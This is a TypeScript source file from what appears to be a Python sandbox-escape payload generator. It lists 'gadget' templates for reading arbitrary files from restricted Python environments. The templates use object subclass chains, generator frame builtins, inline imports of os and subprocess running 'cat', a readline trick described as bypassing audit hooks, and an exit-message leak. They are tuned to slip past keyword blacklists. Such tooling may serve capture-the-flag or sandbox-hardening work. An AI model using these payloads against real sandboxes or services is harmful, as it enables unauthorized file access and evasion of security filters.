import type { Gadget } from '../types';

export const fileGadgets: Gadget[] = [
  // === Direct file read (no dependencies) ===
  {
    id: 'file_open_read',
    description: 'open(path).read() — simplest file read',
    produces: 'file_read',
    requires: {},
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
    template: 'open({path}).read()',
    priority: 0,
  },
  {
    id: 'file_print_open',
    description: 'print(open(path).read()) — file read with stdout output',
    produces: 'file_read',
    requires: {},
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
    template: 'print(open({path}).read())',
    priority: 1,
  },

  // === File read via __builtins__ ===
  {
    id: 'file_builtins_open',
    description: "builtins['open'](path).read()",
    produces: 'file_read',
    requires: { builtins: 'builtins' },
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
    template: "{builtins}['open']({path}).read()",
    priority: 2,
  },
  {
    id: 'file_builtins_open_dict',
    description: "builtins.__dict__['open'](path).read()",
    produces: 'file_read',
    requires: { builtins: 'builtins' },
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
    template: "{builtins}.__dict__['open']({path}).read()",
    priority: 3,
  },
  {
    id: 'file_print_builtins_open',
    description: "print(builtins['open'](path).read())",
    produces: 'file_read',
    requires: { builtins: 'builtins' },
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
    template: "print({builtins}['open']({path}).read())",
    priority: 2,
  },

  // === File read via os ===
  {
    id: 'file_os_system_cat',
    description: "os.system('cat ' + path) — shell-based file read",
    produces: 'file_read',
    requires: { os: 'os_module' },
    template: "{os}.system('cat ' + {path})",
    priority: 5,
  },
  {
    id: 'file_os_popen_cat',
    description: "os.popen('cat ' + path).read() — shell capture",
    produces: 'file_read',
    requires: { os: 'os_module' },
    template: "{os}.popen('cat ' + {path}).read()",
    priority: 4,
  },

  // === File read via subprocess ===
  {
    id: 'file_subprocess_cat',
    description: "subprocess.check_output('cat ' + path, shell=True)",
    produces: 'file_read',
    requires: { subprocess: 'subprocess_module' },
    template: "{subprocess}.check_output('cat ' + {path}, shell=True)",
    priority: 4,
  },

  // === Audit hook bypass: file read without triggering open audit event ===
  {
    id: 'file_readline_history',
    description: 'readline.read_history_file(path) — bypasses open audit hook',
    produces: 'file_read',
    requires: {},
    template: 'readline.read_history_file({path}) or readline.get_history_item(1)',
    priority: 10,
  },

  // === File read via subclass chain ===
  {
    id: 'file_subclass_open',
    description: "subclass → globals → builtins → open(path).read()",
    produces: 'file_read',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[40].__init__.__globals__['__builtins__']['open']({path}).read()",
    priority: 6,
  },

  // === File read via one-liner import io ===
  {
    id: 'file_import_io_open',
    description: "__import__('io').open(path).read() — import io inline",
    produces: 'file_read',
    requires: {},
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
    template: "__import__('io').open({path}).read()",
    priority: 5,
  },

  // === File read via subclass chain ===
  {
    id: 'file_subclass_get_data',
    description: 'subclass → FileLoader.get_data(".", path) — reads file data via loader',
    produces: 'file_read',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[96].__init__.__globals__['__builtins__']['open']({path}).read()",
    priority: 7,
  },
  {
    id: 'file_subclass_import_os_popen_cat',
    description: "subclass → builtins → import os → popen('cat ' + path).read()",
    produces: 'file_read',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[40].__init__.__globals__['__builtins__']['__import__']('os').popen('cat ' + {path}).read()",
    priority: 8,
  },

  // === File read via one-liner inline import ===
  {
    id: 'file_one_liner_os_popen_cat',
    description: "builtins['__import__']('os').popen('cat ' + path).read() — one-liner cat via os",
    produces: 'file_read',
    requires: { builtins: 'builtins' },
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
    template: "{builtins}['__import__']('os').popen('cat ' + {path}).read()",
    priority: 5,
  },
  {
    id: 'file_one_liner_subprocess_cat',
    description: "builtins['__import__']('subprocess').check_output('cat ' + path, shell=True) — one-liner cat via subprocess",
    produces: 'file_read',
    requires: { builtins: 'builtins' },
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
    template: "{builtins}['__import__']('subprocess').check_output('cat ' + {path}, shell=True)",
    priority: 5,
  },
  {
    id: 'file_one_liner_import_io_open',
    description: "builtins['__import__']('io').open(path).read() — one-liner io.open",
    produces: 'file_read',
    requires: { builtins: 'builtins' },
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
    template: "{builtins}['__import__']('io').open({path}).read()",
    priority: 4,
  },

  // === Execution-side-effect file reads ===
  {
    id: 'file_exec_open_read',
    description: 'exec(open(path).read()) — reads and executes Python file',
    produces: 'file_read',
    requires: {},
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
    template: 'exec(open({path}).read())',
    priority: 8,
  },
  {
    id: 'file_exit_leak',
    description: 'exit(open(path).read()) — exfiltrates file content via exit message',
    produces: 'file_read',
    requires: {},
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
    template: 'exit(open({path}).read())',
    priority: 10,
  },

  // === Self-contained no-builtins file gadgets (no deps required) ===
  {
    id: 'file_gen_frame_open',
    description: "(a for a in ()).gi_frame.f_builtins['open']({path}).read() — generator frame builtins to file read",
    produces: 'file_read',
    requires: {},
    template: "(a for a in ()).gi_frame.f_builtins['open']({path}).read()",
    priority: 6,
  },
  {
    id: 'file_gen_frame_import_os_popen_cat',
    description: "(a for a in ()).gi_frame.f_builtins['__import__']('os').popen('cat ' + {path}).read() — gen frame, import os, popen cat",
    produces: 'file_read',
    requires: {},
    template: "(a for a in ()).gi_frame.f_builtins['__import__']('os').popen('cat ' + {path}).read()",
    priority: 7,
  },
  {
    id: 'file_self_list_subclass_open',
    description: "[].__class__.__bases__[0].__subclasses__()[133].__init__.__globals__['__builtins__']['open']({path}).read() — list subclass chain to file read",
    produces: 'file_read',
    requires: {},
    template: "[].__class__.__bases__[0].__subclasses__()[133].__init__.__globals__['__builtins__']['open']({path}).read()",
    priority: 9,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'file_self_dict_subclass_open',
    description: "{}.__class__.__bases__[0].__subclasses__()[133].__init__.__globals__['__builtins__']['open']({path}).read() — dict subclass chain to file read",
    produces: 'file_read',
    requires: {},
    template: "{}.__class__.__bases__[0].__subclasses__()[133].__init__.__globals__['__builtins__']['open']({path}).read()",
    priority: 10,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'file_self_str_subclass_open',
    description: "''.__class__.__bases__[0].__subclasses__()[133].__init__.__globals__['__builtins__']['open']({path}).read() — string subclass chain to file read",
    produces: 'file_read',
    requires: {},
    template: "''.__class__.__bases__[0].__subclasses__()[133].__init__.__globals__['__builtins__']['open']({path}).read()",
    priority: 9,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'file_self_list_subclass_import_os_popen_cat',
    description: "[].__class__.__bases__[0].__subclasses__()[133].__init__.__globals__['__builtins__']['__import__']('os').popen('cat ' + {path}).read() — list subclass to os.popen cat",
    produces: 'file_read',
    requires: {},
    template: "[].__class__.__bases__[0].__subclasses__()[133].__init__.__globals__['__builtins__']['__import__']('os').popen('cat ' + {path}).read()",
    priority: 11,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },

  // === Subclass direct popen cat (bypass __builtins__ — access popen directly from __globals__) ===
  {
    id: 'file_subclass_os_popen_direct_133',
    description: "{base}.__class__.__bases__[0].__subclasses__()[133].__init__.__globals__['popen']('cat ' + {path}).read() — subclass direct to os.popen, bypasses __builtins__",
    produces: 'file_read',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[133].__init__.__globals__['popen']('cat ' + {path}).read()",
    priority: 8,
  },
  {
    id: 'file_subclass_os_popen_direct_142',
    description: "{base}.__class__.__bases__[0].__subclasses__()[142].__init__.__globals__['popen']('cat ' + {path}).read() — subclass direct to os.popen, bypasses __builtins__ (index 142)",
    produces: 'file_read',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[142].__init__.__globals__['popen']('cat ' + {path}).read()",
    priority: 8,
  },
  {
    id: 'file_subclass_os_popen_direct_158',
    description: "{base}.__class__.__bases__[0].__subclasses__()[158].__init__.__globals__['popen']('cat ' + {path}).read() — subclass direct to os.popen, bypasses __builtins__ (index 158, Python 3.11+)",
    produces: 'file_read',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[158].__init__.__globals__['popen']('cat ' + {path}).read()",
    priority: 8,
    minPython: '3.11',
  },
  {
    id: 'file_subclass_os_popen_direct_160',
    description: "{base}.__class__.__bases__[0].__subclasses__()[160].__init__.__globals__['popen']('cat ' + {path}).read() — subclass direct to os.popen, bypasses __builtins__ (index 160, Python 3.11+)",
    produces: 'file_read',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[160].__init__.__globals__['popen']('cat ' + {path}).read()",
    priority: 8,
    minPython: '3.11',
  },
];
